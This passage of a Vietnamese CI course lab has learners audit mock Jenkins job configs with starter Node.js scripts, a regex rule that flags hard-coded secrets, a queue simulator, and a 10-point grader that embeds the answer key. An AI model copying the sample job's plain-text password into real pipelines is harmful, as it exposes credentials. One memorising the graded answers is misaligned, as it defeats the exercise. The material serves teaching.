    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;cd $WORKSPACE
npm ci
npm test
tar czf labflow-$BUILD_NUMBER.tgz src package.json&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;publishers&gt;
    &lt;hudson.tasks.ArtifactArchiver&gt;
      &lt;artifacts&gt;*.tgz&lt;/artifacts&gt;
      &lt;onlyIfSuccessful&gt;true&lt;/onlyIfSuccessful&gt;
    &lt;/hudson.tasks.ArtifactArchiver&gt;
  &lt;/publishers&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-nightly-image/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux &amp;amp;&amp;amp; docker&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;H 2 * * *&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;docker build -t labflow:nightly .&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-deploy-staging/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;20&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;canRoam&gt;true&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;curl -fsS -X POST -H "Authorization: Bearer $STAGING_TOKEN" https://staging.labflow.local/deploy&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
  &lt;buildWrappers&gt;
    &lt;org.jenkinsci.plugins.credentialsbinding.impl.SecretBuildWrapper&gt;
      &lt;bindings&gt;
        &lt;org.jenkinsci.plugins.credentialsbinding.impl.StringBinding&gt;
          &lt;credentialsId&gt;staging-token&lt;/credentialsId&gt;
          &lt;variable&gt;STAGING_TOKEN&lt;/variable&gt;
        &lt;/org.jenkinsci.plugins.credentialsbinding.impl.StringBinding&gt;
      &lt;/bindings&gt;
    &lt;/org.jenkinsci.plugins.credentialsbinding.impl.SecretBuildWrapper&gt;
  &lt;/buildWrappers&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-deploy-prod/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;true&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;export DB_PASSWORD=mat-khau-gia-de-hoc
./deploy.sh production&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-win-installer/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;properties&gt;
    &lt;jenkins.model.BuildDiscarderProperty&gt;
      &lt;strategy class="hudson.tasks.LogRotator"&gt;
        &lt;numToKeep&gt;5&lt;/numToKeep&gt;
      &lt;/strategy&gt;
    &lt;/jenkins.model.BuildDiscarderProperty&gt;
  &lt;/properties&gt;
  &lt;assignedNode&gt;windows&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;false&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.BatchFile&gt;
      &lt;command&gt;call build-installer.bat&lt;/command&gt;
    &lt;/hudson.tasks.BatchFile&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

cat &gt; kho-cu/jobs/labflow-old-report/config.xml &lt;&lt;'XML'
&lt;project&gt;
  &lt;assignedNode&gt;linux&lt;/assignedNode&gt;
  &lt;canRoam&gt;false&lt;/canRoam&gt;
  &lt;disabled&gt;true&lt;/disabled&gt;
  &lt;concurrentBuild&gt;false&lt;/concurrentBuild&gt;
  &lt;triggers&gt;
    &lt;hudson.triggers.TimerTrigger&gt;
      &lt;spec&gt;0 6 * * 1&lt;/spec&gt;
    &lt;/hudson.triggers.TimerTrigger&gt;
  &lt;/triggers&gt;
  &lt;builders&gt;
    &lt;hudson.tasks.Shell&gt;
      &lt;command&gt;node report.js&lt;/command&gt;
    &lt;/hudson.tasks.Shell&gt;
  &lt;/builders&gt;
&lt;/project&gt;
XML

find kho-cu -type f | sort</code></pre>
<p>Chạy <code>bash 00-dung-kho.sh</code>. Output thật trên máy soạn (macOS arm64):</p>
<div class="out">kho-cu/config.xml
kho-cu/jobs/labflow-build/config.xml
kho-cu/jobs/labflow-deploy-prod/config.xml
kho-cu/jobs/labflow-deploy-staging/config.xml
kho-cu/jobs/labflow-nightly-image/config.xml
kho-cu/jobs/labflow-old-report/config.xml
kho-cu/jobs/labflow-win-installer/config.xml
kho-cu/nodes/agent-arm/config.xml
kho-cu/nodes/agent-linux-1/config.xml
kho-cu/nodes/agent-linux-2/config.xml</div>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/config.xml</code></div><div class="lz-nsub">Cấu hình của chính controller. Ở đây <code>numExecutors</code> là 2: built-in node đang có hai ghế build. Đây là điều bài 1.2 bảo phải về 0.</div></div></div><div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/nodes/*/config.xml</code></div><div class="lz-nsub">Mỗi agent một thư mục: số executor, <code>label</code> (nhãn, một hay nhiều từ), <code>mode</code>. Mode <code>EXCLUSIVE</code> nghĩa là máy chỉ nhận job đòi đúng nhãn của nó.</div></div></div><div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>kho-cu/jobs/*/config.xml</code></div><div class="lz-nsub">Mỗi job một thư mục. Thứ bạn từng bấm trên giao diện giờ là các thẻ XML: <code>assignedNode</code>, <code>triggers</code>, <code>builders</code>, <code>publishers</code>.</div></div></div></div>

<h3>Mã khởi đầu 2: bộ đọc doc-kho.mjs</h3>
<p>Lưu thành <code>lab15/doc-kho.mjs</code>. Nó chỉ đọc bằng mẫu chữ, không phải bộ đọc XML đầy đủ. Với tệp XML rút gọn của bài là đủ. Với tệp thật hãy nhớ giới hạn này, ở phần bẫy bên dưới. Hàm <code>khopNhan</code> (khớp nhãn) chỉ hiểu <code>a</code>, <code>a &amp;&amp; b</code> và <code>a || b</code>. Biểu thức nhãn thật của Jenkins còn có ngoặc và dấu <code>!</code>.</p>
<pre><code class="language-javascript">// Đọc một thư mục kiểu JENKINS_HOME và trả về danh sách node, job.
// Đọc bằng mẫu chữ trên XML rút gọn, KHÔNG phải bộ đọc XML đầy đủ.
import fs from 'node:fs';
import path from 'node:path';

const giai = (s) =&gt; s.replace(/&amp;lt;/g, '&lt;').replace(/&amp;gt;/g, '&gt;').replace(/&amp;amp;/g, '&amp;').trim();
const tag = (xml, ten) =&gt; {
  const m = xml.match(new RegExp('&lt;' + ten + '&gt;([&#92;&#92;s&#92;&#92;S]*?)&lt;/' + ten + '&gt;'));
  return m ? giai(m[1]) : null;
};
const docDS = (thuMuc) =&gt; (fs.existsSync(thuMuc)
  ? fs.readdirSync(thuMuc).sort().filter((t) =&gt; fs.existsSync(path.join(thuMuc, t, 'config.xml')))
  : []);

export function docKho(goc) {
  const gocXml = fs.existsSync(path.join(goc, 'config.xml')) ? fs.readFileSync(path.join(goc, 'config.xml'), 'utf8') : '';
  const builtIn = { executors: Number(tag(gocXml, 'numExecutors') ?? 0), mode: tag(gocXml, 'mode') ?? 'NORMAL' };
  const nodes = docDS(path.join(goc, 'nodes')).map((ten) =&gt; {
    const x = fs.readFileSync(path.join(goc, 'nodes', ten, 'config.xml'), 'utf8');
    return { ten, executors: Number(tag(x, 'numExecutors')), mode: tag(x, 'mode'), labels: (tag(x, 'label') ?? '').split(/&#92;s+/).filter(Boolean) };
  });
  const jobs = docDS(path.join(goc, 'jobs')).map((ten) =&gt; {
    const x = fs.readFileSync(path.join(goc, 'jobs', ten, 'config.xml'), 'utf8');
    return {
      ten,
      loai: (x.match(/&lt;([A-Za-z][&#92;w.-]*)[&#92;s&gt;]/) ?? [])[1] ?? '?',
      nhan: tag(x, 'assignedNode'),
      // chỉ job kiểu &lt;project&gt; (freestyle) mới chọn node bằng assignedNode/canRoam
      canRoam: tag(x, 'canRoam') === 'true' || tag(x, 'assignedNode') === null,
      tat: tag(x, 'disabled') === 'true',
      chayChong: tag(x, 'concurrentBuild') === 'true',
      lich: tag(x, 'spec'),
      giuBuild: tag(x, 'numToKeep'),
      lenh: [...x.matchAll(/&lt;command&gt;([&#92;s&#92;S]*?)&lt;&#92;/command&gt;/g)].map((m) =&gt; giai(m[1])).join('&#92;n'),
      biMat: [...x.matchAll(/&lt;credentialsId&gt;([&#92;s&#92;S]*?)&lt;&#92;/credentialsId&gt;/g)].map((m) =&gt; giai(m[1])),
    };
  });
  return { builtIn, nodes, jobs };
}

// Biểu thức nhãn rút gọn: chỉ hiểu "a", "a &amp;&amp; b", "a || b". KHÔNG hiểu ngoặc hay dấu !.
export function khopNhan(bieuThuc, nhanCuaNode) {
  return bieuThuc.split('||').some((nhom) =&gt; nhom.split('&amp;&amp;').every((n) =&gt; nhanCuaNode.includes(n.trim())));
}</code></pre>

<h3>Mã khởi đầu 3: kiem-ke.mjs, mới biết một luật</h3>
<p>Lưu thành <code>lab15/kiem-ke.mjs</code>. Bảng <code>LUAT</code> (luật) là chỗ bạn làm việc: mỗi luật là một hàm nhận một job và trả về đúng/sai. Bản khởi đầu mới có luật <code>da-tat</code>.</p>
<pre><code class="language-javascript">// Dùng: node kiem-ke.mjs kho-cu [--json]
import { docKho } from './doc-kho.mjs';

const goc = process.argv[2] ?? 'kho-cu';
const kho = docKho(goc);

// Mỗi luật nhận một job và trả về true nếu job vi phạm.
const LUAT = {
  'da-tat': (j) =&gt; j.tat,
  // TODO: thêm năm luật còn lại (xem bảng yêu cầu). Gợi ý: khopNhan() có sẵn trong doc-kho.mjs
};

const ket = {};
for (const j of kho.jobs) ket[j.ten] = Object.entries(LUAT).filter(([, kiem]) =&gt; kiem(j)).map(([ma]) =&gt; ma);

const noiChay = (j) =&gt; (j.loai !== 'project' ? 'trong-script' : j.canRoam ? 'bat-ky' : &#96;label:&#36;{j.nhan}&#96;);

if (process.argv.includes('--json')) {
  console.log(JSON.stringify({
    soJob: kho.jobs.length,
    soNode: kho.nodes.length,
    noiChay: Object.fromEntries(kho.jobs.map((j) =&gt; [j.ten, noiChay(j)])),
    phatHien: ket,
  }, null, 2));
} else {
  console.log(&#96;built-in: &#36;{kho.builtIn.executors} executor | node: &#36;{kho.nodes.map((n) =&gt; &#96;&#36;{n.ten}(&#36;{n.executors}; &#36;{n.labels.join(',')})&#96;).join(' ')}&#96;);
  console.log('job'.padEnd(24) + 'nơi chạy'.padEnd(22) + 'lịch'.padEnd(14) + 'giữ build  phát hiện');
  for (const j of kho.jobs) {
    console.log(j.ten.padEnd(24) + noiChay(j).padEnd(22) + (j.lich ?? '-').padEnd(14) + String(j.giuBuild ?? '-').padEnd(11) + (ket[j.ten].join(',') || '-'));
  }
}</code></pre>
<p>Chạy <code>node kiem-ke.mjs kho-cu</code>. Output thật:</p>
<div class="out">built-in: 2 executor | node: agent-arm(1; arm64) agent-linux-1(2; linux,docker) agent-linux-2(1; linux)
job                     nơi chạy              lịch          giữ build  phát hiện
labflow-build           label:linux           H/5 * * * *   10         -
labflow-deploy-prod     label:linux           -             -          -
labflow-deploy-staging  bat-ky                -             20         -
labflow-nightly-image   label:linux &amp;&amp; docker H 2 * * *     -          -
labflow-old-report      label:linux           0 6 * * 1     -          da-tat
labflow-win-installer   label:windows         -             5          -</div>
<p>Đọc bảng này như đọc sổ kho. Hai việc đã đúng ngay: bạn đếm được sáu job và biết mỗi job đòi máy nào. Nhưng cột cuối còn gần như trống. Chỉ <code>labflow-old-report</code> bị đánh dấu, dù nhìn lướt đã thấy <code>labflow-deploy-staging</code> ghi <code>bat-ky</code> (máy nào cũng được, kể cả built-in node còn hai ghế) và <code>labflow-win-installer</code> đòi nhãn <code>windows</code> trong khi không máy nào có nhãn đó.</p>

<h3>Sáu luật bạn cần thêm</h3>
<p>Mỗi luật là một câu hỏi có/không về một job. Đừng đoán, hãy đọc <code>config.xml</code> của từng job rồi trả lời.</p>
<table><thead><tr><th>Mã luật</th><th>Nghĩa</th><th>Vì sao nguy</th><th>Ôn ở</th></tr></thead><tbody>
<tr><td><code>chay-tren-controller</code></td><td>Job freestyle không đòi nhãn, trong khi built-in node còn executor và nhận job tự do</td><td>Build chạy cùng máy giữ <code>secrets/</code> và mọi cấu hình</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td><code>nhan-mo-coi</code></td><td>Job đòi nhãn mà không node nào có nhãn đó</td><td>Nằm hàng đợi mãi, không ai báo lỗi, tới khi có người hỏi "sao chưa có bản build"</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">1.2</a></td></tr>
<tr><td><code>bi-mat-thang</code></td><td>Lệnh shell có tên biến nghe như bí mật (<code>PASSWORD</code>, <code>TOKEN</code>…) gán một giá trị viết thẳng</td><td>Lộ trong Git, trong log, trong bản sao lưu</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td><code>khong-gioi-han-lich-su</code></td><td>Không có <code>numToKeep</code></td><td>Lịch sử build phình, đầy đĩa controller</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
<tr><td><code>chay-chong-deploy</code></td><td>Job tên chứa <code>deploy</code> mà cho chạy chồng</td><td>Hai lượt deploy giẫm lên nhau</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a></td></tr>
<tr><td><code>da-tat</code></td><td>Job bị tắt (<code>disabled</code>)</td><td>Có thể bỏ được, nhưng phải lưu cấu hình trước</td><td><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">1.3</a></td></tr>
</tbody></table>

<h3>Rubric: bộ chấm 10 điểm chạy trên máy bạn</h3>
<p>Rubric (bảng tiêu chí chấm điểm) ở đây là một chương trình, nên bạn không tự chấm nương tay được. Nó chạy <code>kiem-ke.mjs --json</code> của bạn rồi so với đáp án chuẩn.</p>
<table><thead><tr><th>#</th><th>Tiêu chí</th><th>Điểm</th></tr></thead><tbody>
<tr><td>1</td><td>Đếm đúng 6 job và 3 node</td><td>1</td></tr>
<tr><td>2</td><td>Nơi chạy của cả 6 job đúng</td><td>2</td></tr>
<tr><td>3</td><td><code>chay-tren-controller</code> đúng tập job (không thiếu, không thừa)</td><td>1,5</td></tr>
<tr><td>4</td><td><code>nhan-mo-coi</code> đúng tập job</td><td>1,5</td></tr>
<tr><td>5</td><td><code>bi-mat-thang</code> đúng và không báo nhầm job dùng credentials</td><td>2</td></tr>
<tr><td>6</td><td><code>da-tat</code>, <code>khong-gioi-han-lich-su</code>, <code>chay-chong-deploy</code> (mỗi luật một phần ba)</td><td>1</td></tr>
<tr><td>7</td><td><code>Jenkinsfile.build</code> khớp <code>config.xml</code> (sáu ý) và <code>ci/build.sh</code> qua shellcheck</td><td>1</td></tr>
</tbody></table>
<p>Lưu bộ chấm thành <code>lab15/cham.mjs</code>. Nó kiểm Jenkinsfile bằng chữ, không chạy Groovy (ngôn ngữ của Jenkinsfile) vì máy bạn có thể chưa có Jenkins ở bước này.</p>
<pre><code class="language-javascript">// Dùng: node cham.mjs [thư-mục-bài-làm] [kho]    (mặc định: . và kho-cu)
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const bai = path.resolve(process.argv[2] ?? '.');
const kho = path.resolve(process.argv[3] ?? 'kho-cu');

let kq;
try {
  kq = JSON.parse(execFileSync('node', ['kiem-ke.mjs', kho, '--json'], { cwd: bai, encoding: 'utf8' }));
} catch (e) {
  console.log('Không chạy được kiem-ke.mjs --json:', String(e.message).split('&#92;n')[0]);
  process.exit(1);
}

// Đáp án chuẩn: luật -&gt; tập job vi phạm
const DAP_AN = {
  'chay-tren-controller': ['labflow-deploy-staging'],
  'nhan-mo-coi': ['labflow-win-installer'],
  'bi-mat-thang': ['labflow-deploy-prod'],
  'da-tat': ['labflow-old-report'],
  'khong-gioi-han-lich-su': ['labflow-deploy-prod', 'labflow-nightly-image', 'labflow-old-report'],
  'chay-chong-deploy': ['labflow-deploy-prod'],
};
const NOI_CHAY = {
  'labflow-build': 'label:linux', 'labflow-nightly-image': 'label:linux &amp;&amp; docker', 'labflow-deploy-staging': 'bat-ky',
  'labflow-deploy-prod': 'label:linux', 'labflow-win-installer': 'label:windows', 'labflow-old-report': 'label:linux',
};
const tapJob = (ma) =&gt; Object.entries(kq.phatHien ?? {}).filter(([, v]) =&gt; v.includes(ma)).map(([j]) =&gt; j).sort().join(',');
const dung = (ma) =&gt; tapJob(ma) === [...DAP_AN[ma]].sort().join(',');

const diem = [];
const them = (ten, toiDa, duoc) =&gt; diem.push([ten, toiDa, Math.round(duoc * 100) / 100]);
them('Đếm đúng 6 job và 3 node', 1, kq.soJob === 6 &amp;&amp; kq.soNode === 3 ? 1 : 0);
them('Nơi chạy của 6 job', 2, 2 * Object.entries(NOI_CHAY).filter(([j, v]) =&gt; kq.noiChay?.[j] === v).length / 6);
them('chay-tren-controller đúng tập job', 1.5, dung('chay-tren-controller') ? 1.5 : 0);
them('nhan-mo-coi đúng tập job', 1.5, dung('nhan-mo-coi') ? 1.5 : 0);
them('bi-mat-thang đúng, không báo nhầm job dùng credentials', 2, dung('bi-mat-thang') ? 2 : 0);
them('da-tat, khong-gioi-han-lich-su, chay-chong-deploy', 1, ['da-tat', 'khong-gioi-han-lich-su', 'chay-chong-deploy'].filter(dung).length / 3);

// Jenkinsfile.build: kiểm bằng chữ, KHÔNG chạy Groovy
const doc = (f) =&gt; (fs.existsSync(path.join(bai, f)) ? fs.readFileSync(path.join(bai, f), 'utf8') : '');
const jf = doc('Jenkinsfile.build');
let sc = false;
if (fs.existsSync(path.join(bai, 'ci/build.sh'))) {
  try { execFileSync('shellcheck', ['ci/build.sh'], { cwd: bai, stdio: 'pipe' }); sc = true; } catch { sc = false; }
}
const kiemJf = [
  /agent&#92;s*&#92;{&#92;s*label&#92;s+'linux'&#92;s*&#92;}/.test(jf), jf.includes("pollSCM('H/5 * * * *')"), jf.includes("numToKeepStr: '10'"),
  /archiveArtifacts&#92;s+artifacts:&#92;s*'&#92;*&#92;.tgz'/.test(jf), jf.includes('disableConcurrentBuilds()'), sc,
];
them('Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck', 1, kiemJf.filter(Boolean).length / 6);

let tong = 0;
for (const [ten, toiDa, duoc] of diem) { tong += duoc; console.log(&#96;&#36;{String(duoc.toFixed(2)).padStart(5)} / &#36;{toiDa.toFixed(1)}  &#36;{ten}&#96;); }
console.log(&#96;TỔNG: &#36;{tong.toFixed(2)} / 10&#96;);</code></pre>
<p>Chạy <code>node cham.mjs . kho-cu</code> ngay với mã khởi đầu để biết điểm xuất phát. Output thật:</p>
<div class="out"> 1.00 / 1.0  Đếm đúng 6 job và 3 node
 2.00 / 2.0  Nơi chạy của 6 job
 0.00 / 1.5  chay-tren-controller đúng tập job
 0.00 / 1.5  nhan-mo-coi đúng tập job
 0.00 / 2.0  bi-mat-thang đúng, không báo nhầm job dùng credentials
 0.33 / 1.0  da-tat, khong-gioi-han-lich-su, chay-chong-deploy
 0.00 / 1.0  Jenkinsfile.build khớp config.xml (6 ý) + ci/build.sh qua shellcheck
TỔNG: 3.33 / 10</div>
<p>Điểm 3,33 cho thấy hai thứ đã có sẵn (đếm và nơi chạy), cộng một phần ba của mục 6. Từ đây tới 10 là phần của bạn.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "máy quét im lặng nghĩa là sạch".</strong> Luật <code>bi-mat-thang</code> chỉ bắt dạng <code>TÊN=giá-trị-viết-thẳng</code>. Nó không bắt <code>curl -u admin:matkhau</code>, không bắt chuỗi đã mã hoá base64, không bắt bí mật nằm trong tệp script mà job gọi tới. Luật <code>nhan-mo-coi</code> cũng có chỗ mù: Jenkins coi tên node là một nhãn nữa, nên job đòi đúng tên <code>agent-linux-1</code> là hợp lệ, còn <code>khopNhan</code> của bạn sẽ báo nhầm. Cách tránh: ghi vào bản đồ câu "đã kiểm theo những luật này, KHÔNG kiểm những điều kia", và luôn nhìn tay ít nhất một job nguy nhất.</p></div>

<h3>Gợi ý ba bậc: đọc từng bậc một</h3>
<p>Tự làm trước. Kẹt mới đọc bậc 1, rồi 2, rồi 3.</p>
<h4>Bậc 1: hướng nghĩ</h4>
<ul><li>Viết ra giấy câu hỏi của từng luật trước khi viết hàm. Ví dụ: "job này có thể bị gán cho máy controller không?"</li><li>Với nhãn, hỏi "<em>có máy nào</em> đủ nhãn không", đừng hỏi "tên nhãn này có trong danh sách không". Vì có job đòi <code>linux &amp;&amp; docker</code>.</li><li>Với bí mật, hỏi "tên biến nghe như bí mật <em>và</em> giá trị viết thẳng". Hai điều kiện phải cùng đúng.</li></ul>
<h4>Bậc 2: tên các trường</h4>
<ul><li>Job đã có sẵn <code>j.loai</code>, <code>j.canRoam</code>, <code>j.nhan</code>, <code>j.giuBuild</code>, <code>j.chayChong</code>, <code>j.lenh</code>. Controller là <code>kho.builtIn.executors</code> và <code>kho.builtIn.mode</code>.</li><li>Nhãn: <code>kho.nodes.some((n) =&gt; khopNhan(j.nhan, n.labels))</code>.</li><li>Job <code>labflow-deploy-staging</code> dùng <code>$STAGING_TOKEN</code> chứ không gán giá trị, nên tên biến không đứng ngay trước dấu <code>=</code> kèm một giá trị. Chọn mẫu chữ sao cho nó không dính.</li></ul>
<h4>Bậc 3: gần lời giải</h4>
<ul><li><code>chay-tren-controller</code> = job là <code>project</code> và <code>canRoam</code> và controller còn executor và mode <code>NORMAL</code>.</li><li><code>nhan-mo-coi</code> = job là <code>project</code> và không <code>canRoam</code> và không node nào khớp.</li><li><code>bi-mat-thang</code> = mẫu chữ <code>(PASSWORD|SECRET|TOKEN…)</code> rồi <code>=</code> rồi một ký tự không phải <code>$</code>.</li><li>Phần Jenkinsfile: năm khối <code>agent</code>, <code>options</code>, <code>triggers</code>, <code>stages</code>, <code>post</code>. Ô shell đưa vào <code>ci/build.sh</code>, có <code>set -euo pipefail</code> và đặt dấu nháy kép quanh biến.</li></ul>

<h3>Mô phỏng hàng đợi: một buổi sáng đông việc</h3>
<p>Kiểm kê cho biết <em>cấu hình</em> có chỗ nguy. Mô phỏng cho thấy chỗ nguy đó hiện ra thế nào khi có tải. Lưu thành <code>lab15/hang-doi.mjs</code>. Giờ tới và thời lượng build do bài tự đặt, không đo từ Jenkins thật.</p>
<pre><code class="language-javascript">// Dùng: node hang-doi.mjs kho-cu            (so hai tình huống: kho như đang có, và sau khi sửa)
import { docKho, khopNhan } from './doc-kho.mjs';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/glossary: mỗi executor chạy một việc, nhãn chọn node, việc thừa nằm hàng đợi; job không cho chạy chồng thì lượt sau chờ lượt trước');
console.log('GIẢ ĐỊNH: chọn node còn ghế đầu tiên theo tên; Jenkins thật có thể chọn khác. Giờ tới và thời lượng dưới đây do bài tự đặt.');

// [job, phút tới, phút chạy]
const TOI = [
  ['labflow-nightly-image', 0, 12], ['labflow-deploy-staging', 0, 6], ['labflow-build', 0, 4],
  ['labflow-build', 1, 4], ['labflow-win-installer', 2, 10],
  ['labflow-deploy-prod', 3, 5], ['labflow-deploy-prod', 4, 5],
];

function chay(kho, ten) {
  const node = [{ ten: 'built-in', executors: kho.builtIn.executors, labels: [], mode: kho.builtIn.mode }, ...kho.nodes]
    .map((n) =&gt; ({ ...n, ranhLuc: Array(n.executors).fill(0) }));
  const job = Object.fromEntries(kho.jobs.map((j) =&gt; [j.ten, j]));
  const cuoiCuaJob = {};
  console.log(&#96;&#92;n== &#36;{ten} ==&#96;);
  for (const [tenJob, toi, phut] of TOI) {
    const j = job[tenJob];
    const hopLe = node.filter((n) =&gt; n.executors &gt; 0 &amp;&amp; (j.canRoam ? n.mode === 'NORMAL' : khopNhan(j.nhan, n.labels)));
    if (hopLe.length === 0) { console.log(&#96;&#36;{tenJob.padEnd(24)} tới &#36;{String(toi).padStart(2)}  KẸT: không node nào có ghế và khớp nhãn "&#36;{j.nhan}" — nằm hàng đợi mãi&#96;); continue; }
    let tot = null;
    for (const n of hopLe) n.ranhLuc.forEach((t, i) =&gt; { const bd = Math.max(toi, t); if (!tot || bd &lt; tot.bd) tot = { n, i, bd }; });
    if (!j.chayChong) tot.bd = Math.max(tot.bd, cuoiCuaJob[tenJob] ?? 0);
    const chong = j.chayChong &amp;&amp; (cuoiCuaJob[tenJob] ?? 0) &gt; tot.bd;
    tot.n.ranhLuc[tot.i] = tot.bd + phut;
    cuoiCuaJob[tenJob] = Math.max(cuoiCuaJob[tenJob] ?? 0, tot.bd + phut);
    console.log(&#96;&#36;{tenJob.padEnd(24)} tới &#36;{String(toi).padStart(2)}  chạy ở &#36;{tot.n.ten.padEnd(14)} chờ &#36;{String(tot.bd - toi).padStart(2)} phút&#36;{chong ? '  &lt;-- CHẠY CHỒNG với lượt trước' : ''}&#96;);
  }
}

const kho = docKho(process.argv[2] ?? 'kho-cu');
chay(kho, 'A. kho như đang có');

// Sửa theo kiểm kê: built-in 0 executor, deploy-staging đòi nhãn linux, deploy-prod không cho chạy chồng.
const sua = structuredClone(kho);
sua.builtIn.executors = 0;
for (const j of sua.jobs) {
  if (j.ten === 'labflow-deploy-staging') { j.canRoam = false; j.nhan = 'linux'; }
  if (j.ten === 'labflow-deploy-prod') j.chayChong = false;
}
chay(sua, 'B. sau khi sửa (built-in 0 executor; staging đòi linux; prod không chạy chồng)');</code></pre>
<p>Chạy <code>node hang-doi.mjs kho-cu</code>. Output thật của lần chạy này:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/glossary: mỗi executor chạy một việc, nhãn chọn node, việc thừa nằm hàng đợi; job không cho chạy chồng thì lượt sau chờ lượt trước
GIẢ ĐỊNH: chọn node còn ghế đầu tiên theo tên; Jenkins thật có thể chọn khác. Giờ tới và thời lượng dưới đây do bài tự đặt.

== A. kho như đang có ==
labflow-nightly-image    tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-deploy-staging   tới  0  chạy ở built-in       chờ  0 phút
labflow-build            tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-build            tới  1  chạy ở agent-linux-2  chờ  3 phút
labflow-win-installer    tới  2  KẸT: không node nào có ghế và khớp nhãn "windows" — nằm hàng đợi mãi
labflow-deploy-prod      tới  3  chạy ở agent-linux-1  chờ  1 phút
labflow-deploy-prod      tới  4  chạy ở agent-linux-2  chờ  4 phút  &lt;-- CHẠY CHỒNG với lượt trước

== B. sau khi sửa (built-in 0 executor; staging đòi linux; prod không chạy chồng) ==
labflow-nightly-image    tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-deploy-staging   tới  0  chạy ở agent-linux-1  chờ  0 phút
labflow-build            tới  0  chạy ở agent-linux-2  chờ  0 phút
labflow-build            tới  1  chạy ở agent-linux-2  chờ  3 phút
labflow-win-installer    tới  2  KẸT: không node nào có ghế và khớp nhãn "windows" — nằm hàng đợi mãi
labflow-deploy-prod      tới  3  chạy ở agent-linux-1  chờ  3 phút
labflow-deploy-prod      tới  4  chạy ở agent-linux-2  chờ  7 phút</div>
<p>Đọc kết quả theo bốn ý:</p>
<ul>
<li><strong>Tình huống A, dòng <code>labflow-deploy-staging</code>:</strong> chạy ở <code>built-in</code>. Build deploy đang chạy trên chính máy controller. Đây là hậu quả của <code>chay-tren-controller</code>.</li>
<li><strong>Dòng <code>labflow-win-installer</code>:</strong> KẸT. Không có dòng lỗi nào trong Jenkins thật cho việc này. Bạn chỉ thấy job đứng yên trong hàng đợi, cho tới khi có người để ý.</li>
<li><strong>Hai lượt <code>labflow-deploy-prod</code>:</strong> lượt thứ hai chạy chồng với lượt trước. Với deploy thật, hai lượt chạy cùng lúc là công thức cho trạng thái nửa cũ nửa mới.</li>
<li><strong>Tình huống B:</strong> sửa xong thì không còn gì chạy trên controller và không còn deploy chồng. Cái giá cũng hiện ra: lượt deploy-prod đầu chờ 3 phút thay vì 1, vì <code>deploy-staging</code> giờ cũng ngồi vào hàng chờ của agent. An toàn có giá, và giá đó trả bằng executor (bài 1.2): hoặc thêm ghế, hoặc chấp nhận chờ.</li>
</ul>
